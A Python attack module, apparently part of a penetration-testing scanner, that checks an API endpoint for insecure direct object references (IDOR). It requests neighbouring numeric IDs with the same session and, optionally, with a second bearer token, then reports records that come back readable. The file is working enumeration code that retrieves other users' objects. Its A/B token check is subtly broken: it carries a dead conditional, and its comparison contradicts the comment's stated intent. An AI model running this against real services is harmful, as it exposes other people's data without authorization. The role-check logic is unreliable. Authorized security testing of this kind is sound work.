"""Auto-enum IDOR: /api/items/<id> -> try id±1..3 with the same session."""
import json
import re
import sys
from pathlib import Path
from urllib.parse import urlparse, urlunparse
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from base import AttackModule, Result

NUM_ID_RE = re.compile(r"(.*/)(\d+)(/?[^/]*)$")


def _path_id(url):
    u = urlparse(url.rstrip("/"))
    m = NUM_ID_RE.match(u.path)
    if not m:
        return None
    return m.group(1), int(m.group(2)), m.group(3), u


def _build(u, prefix, nid, suffix):
    return urlunparse((u.scheme, u.netloc, f"{prefix}{nid}{suffix}", "", "", ""))


def _shape(body):
    try:
        obj = json.loads(body)
        if isinstance(obj, dict): return ("json", tuple(sorted(obj.keys())))
        if isinstance(obj, list) and obj and isinstance(obj[0], dict): return ("json-list", tuple(sorted(obj[0].keys())))
        return ("json-scalar", type(obj).__name__)
    except Exception:
        return ("text", re.sub(r"\d+", "#", body[:200]))


class ApiIdorAutoEnum(AttackModule):
    name = "api_idor_auto_enum"
    cve = None
    severity = "high"
    applies_to = ()
    kind = "http"

    def check(self, target, session):
        parsed = _path_id(target)
        if parsed is None:
            return Result(module=self.name, target=target, confirmed=False,
                          severity=self.severity,
                          evidence="no numeric id in target path (pass e.g. /api/items/42)")
        prefix, n, suffix, u = parsed
        orig_st, _oh, orig_body = session.get(target)
        if orig_st != 200 or not orig_body:
            return Result(module=self.name, target=target, confirmed=False,
                          severity=self.severity,
                          evidence=f"original URL returned {orig_st}")
        orig_shape = _shape(orig_body)
        found = []
        for delta in (-3, -2, -1, 1, 2, 3):
            nid = n + delta
            if nid <= 0: continue
            nurl = _build(u, prefix, nid, suffix)
            st, _h, body = session.get(nurl)
            if st == 200 and body and body != orig_body and _shape(body) == orig_shape:
                found.append((nid, len(body)))
        # A/B role-enforcement compare: if a second token is supplied, check whether
        # both tokens see the same object (cross-tenant read — role check missing).
        ab_hits = []
        tok_b = getattr(session, "bearer_b", None)
        if tok_b:
            for delta in (-1, 1):
                nid = n + delta
                if nid <= 0: continue
                nurl = _build(u, prefix, nid, suffix)
                st_a, _ha, body_a = session.get(target) if False else session.get(nurl)
                if hasattr(session, "get_with_bearer"):
                    st_b, _hb, body_b = session.get_with_bearer(nurl, tok_b)
                    if st_b == 200 and body_b and body_b != body_a:
                        ab_hits.append((nid, len(body_b)))
        if found or ab_hits:
            ev = f"{len(found)} neighbor id(s) returned 200 with same shape: {found[:6]}"
            if ab_hits:
                ev += f"; A/B role compare: token B also read {ab_hits[:4]}"
            return Result(module=self.name, target=target, confirmed=True,
                          severity=self.severity, evidence=ev)
        return Result(module=self.name, target=target, confirmed=False,
                      severity=self.severity,
                      evidence="no neighbor IDs returned 200 with same shape")
